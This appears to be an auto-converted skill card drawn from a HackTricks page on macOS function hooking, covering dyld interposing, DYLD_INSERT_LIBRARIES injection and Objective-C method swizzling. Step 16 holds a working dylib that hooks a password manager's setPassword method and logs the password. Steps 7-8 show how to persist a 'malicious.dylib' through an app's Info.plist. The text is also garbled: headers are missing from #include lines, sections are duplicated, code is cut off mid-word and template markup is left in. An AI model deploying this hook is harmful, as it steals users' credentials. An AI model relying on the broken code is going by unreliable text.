---
id: challenge-macos-function-hooking-40d16b
name: macOS Function Hooking
description: Create a dylib with an interpose (DATA_interpose) section (or a section flagged with S_INTERPOSING) containing tuples of function pointers that refer to the original and the replacement functions. Then, inject the dylib with DYLD_INSERT_LIBRARIES (the interposing needs occur before the main app loads). Obviously the restrictions applied to the use of DYLD_INSERT_LIBRARIES applies here also.
category: misc
triggers: [macos function hooking, general, unknown, macos, function, hooking]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-b9c3cb26949e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS Function Hooking

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-b9c3cb26949e.json` (`TECH-63009646175F3303`)
**Source validation:** `imported`

## When to use

- macOS Function Hooking
- general
- Unknown

## Steps

### 1. Interpose printf

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% endtabs %}

```bash
// gcc -dynamiclib interpose.c -o interpose.dylib
#include 
#include 

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

### 2. Interpose printf (command 2)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% endtabs %}

```bash
//gcc hello.c -o hello
#include 

int main() {
    printf("Hello World!\n");
    return 0;
}
```

### 3. Interpose printf (command 3)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% endtabs %}

```bash
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include 

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

### 4. Accessing the raw methods

It's possible to access the information of the methods such as name, number of params or address like in the following example: Documented artifact: // gcc -framework Foundation test.m -o test #import #import #import int main() { // Get class of the variable NSString* str = @"This is an example"; Class strClass = [str class]; NSLog(@"str's Class name: %s", class_getName(strClass)); // Get parent class of a class Class strSuper = class_getSuperclass(strClass); NSLog(@"Superclass name: %@",NSStringFromClass(strSuper)); // Get information about a method SEL sel = @selector(length); NSLog(@"Selector name: %@", NSStringFromSelector(sel)); Method m = class_getInstanceMethod(strClass,sel); NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m)); NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m)); // Iterate through the class hierarchy NSLog(@"Listing methods:"); Class currentClass = strClass; while (currentClass != NULL) { unsigned int inheritedMetho

### 5. Method Swizzling with method\_exchangeImplementations

The function method_exchangeImplementations allows to change the address of the implementation of one function for the other. {% hint style="danger" %} So when a function is called what is executed is the other one. {% endhint %} {% hint style="warning" %} In this case if the implementation code of the legit method verifies the method name it could detect this swizzling and prevent it from running. The following technique doesn't have this restriction. {% endhint %}

```bash
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import 
#import 

// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really colled

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

### 6. Method Swizzling with method\_setImplementation

The previous format is weird because you are changing the implementation of 2 methods one from the other. Using the function method_setImplementation you can change the implementation of a method for the other one. Just remember to store the address of the implementation of the original one if you are going to to call it from the new implementation before overwriting it because later it will be much complicated to locate that address. Documented artifact: #import #import #import static IMP original_substringFromIndex = NULL; @interface NSString (Swizzlestring) - (NSString *)swizzledSubstringFromIndex:(NSUInteger)from; @end @implementation NSString (Swizzlestring) - (NSString *)swizzledSubstringFromIndex:(NSUInteger)from { NSLog(@"Custom implementation of substringFromIndex:"); // Call the original implementation using objc_msgSendSuper return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from); } @end int main(int argc, const char * argv[]) { @autoreleas

### 7. Hooking Attack Methodology

In this page different ways to hook functions were discussed. However, they involved running code inside the process to attack. In order to do that the easiest technique to use is to inject a Dyld via environment variables or hijacking. However, I guess this could also be done via Dylib process injection. However, both options are limited to unprotected binaries/processes. Check each technique to learn more about the limitations. However, a function hooking attack is very specific, an attacker w Documented artifact: LSEnvironment DYLD_INSERT_LIBRARIES /Applications/Application.app/Contents/malicious.dylib

### 8. Hooking Attack Methodology (command 2)

In this page different ways to hook functions were discussed. However, they involved running code inside the process to attack. In order to do that the easiest technique to use is to inject a Dyld via environment variables or hijacking. However, I guess this could also be done via Dylib process injection. However, both options are limited to unprotected binaries/processes. Check each technique to learn more about the limitations. However, a function hooking attack is very specific, an attacker w

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

### 9. Interpose printf

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" overflow="wrap" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} {% hint style="warning" %} The DYLD_PRINT_INTERPOSTING env variable can be used to debug interposing and will print the interpose process. {% endhint %} Also note that interposing occurs between the process and the loaded libraries, it doesn't work with the shared library cache.

```bash
// gcc -dynamiclib interpose.c -o interpose.dylib
#include 
#include 

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

### 10. Interpose printf (command 2)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" overflow="wrap" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} {% hint style="warning" %} The DYLD_PRINT_INTERPOSTING env variable can be used to debug interposing and will print the interpose process. {% endhint %} Also note that interposing occurs between the process and the loaded libraries, it doesn't work with the shared library cache.

```bash
//gcc hello.c -o hello
#include 

int main() {
    printf("Hello World!\n");
    return 0;
}
```

### 11. Interpose printf (command 3)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" overflow="wrap" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} {% hint style="warning" %} The DYLD_PRINT_INTERPOSTING env variable can be used to debug interposing and will print the interpose process. {% endhint %} Also note that interposing occurs between the process and the loaded libraries, it doesn't work with the shared library cache.

```bash
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include 

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

### 12. Dynamic Interposing

Now it's also possible to interpose a function dynamically using the function dyld_dynamic_interpose. This allows to programatically interpose a function in run time instead of doing it only from the begining. It's just needed to indicate the tuples of the function to replace and the replacement function.

```bash
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### 13. Accessing the raw methods

It's possible to access the information of the methods such as name, number of params or address like in the following example: {% code overflow="wrap" %} Documented artifact: // gcc -framework Foundation test.m -o test #import #import #import int main() { // Get class of the variable NSString* str = @"This is an example"; Class strClass = [str class]; NSLog(@"str's Class name: %s", class_getName(strClass)); // Get parent class of a class Class strSuper = class_getSuperclass(strClass); NSLog(@"Superclass name: %@",NSStringFromClass(strSuper)); // Get information about a method SEL sel = @selector(length); NSLog(@"Selector name: %@", NSStringFromSelector(sel)); Method m = class_getInstanceMethod(strClass,sel); NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m)); NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m)); // Iterate through the class hierarchy NSLog(@"Listing methods:"); Class currentClass = strClass; while (currentClass != NULL) { 

### 14. Method Swizzling with method\_exchangeImplementations

The function method_exchangeImplementations allows to change the address of the implementation of one function for the other. {% hint style="danger" %} So when a function is called what is executed is the other one. {% endhint %} {% code overflow="wrap" %} {% hint style="warning" %} In this case if the implementation code of the legit method verifies the method name it could detect this swizzling and prevent it from running. The following technique doesn't have this restriction. {% endhint %}

```bash
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import 
#import 

// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really colled

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

### 15. Method Swizzling with method\_setImplementation

The previous format is weird because you are changing the implementation of 2 methods one from the other. Using the function method_setImplementation you can change the implementation of a method for the other one. Just remember to store the address of the implementation of the original one if you are going to to call it from the new implementation before overwriting it because later it will be much complicated to locate that address. {% code overflow="wrap" %} Documented artifact: #import #import #import static IMP original_substringFromIndex = NULL; @interface NSString (Swizzlestring) - (NSString *)swizzledSubstringFromIndex:(NSUInteger)from; @end @implementation NSString (Swizzlestring) - (NSString *)swizzledSubstringFromIndex:(NSUInteger)from { NSLog(@"Custom implementation of substringFromIndex:"); // Call the original implementation using objc_msgSendSuper return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from); } @end int main(int argc, const c

### 16. Library example

{% code overflow="wrap" %}

```bash
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include 
#import 

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);
    
    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));
    
    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## Placeholders to review

`DYLD_INTERPOSE`, `CONTAINS`, `IMP`, `NULL`, `BOOL`, `SEL`, `NSURL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
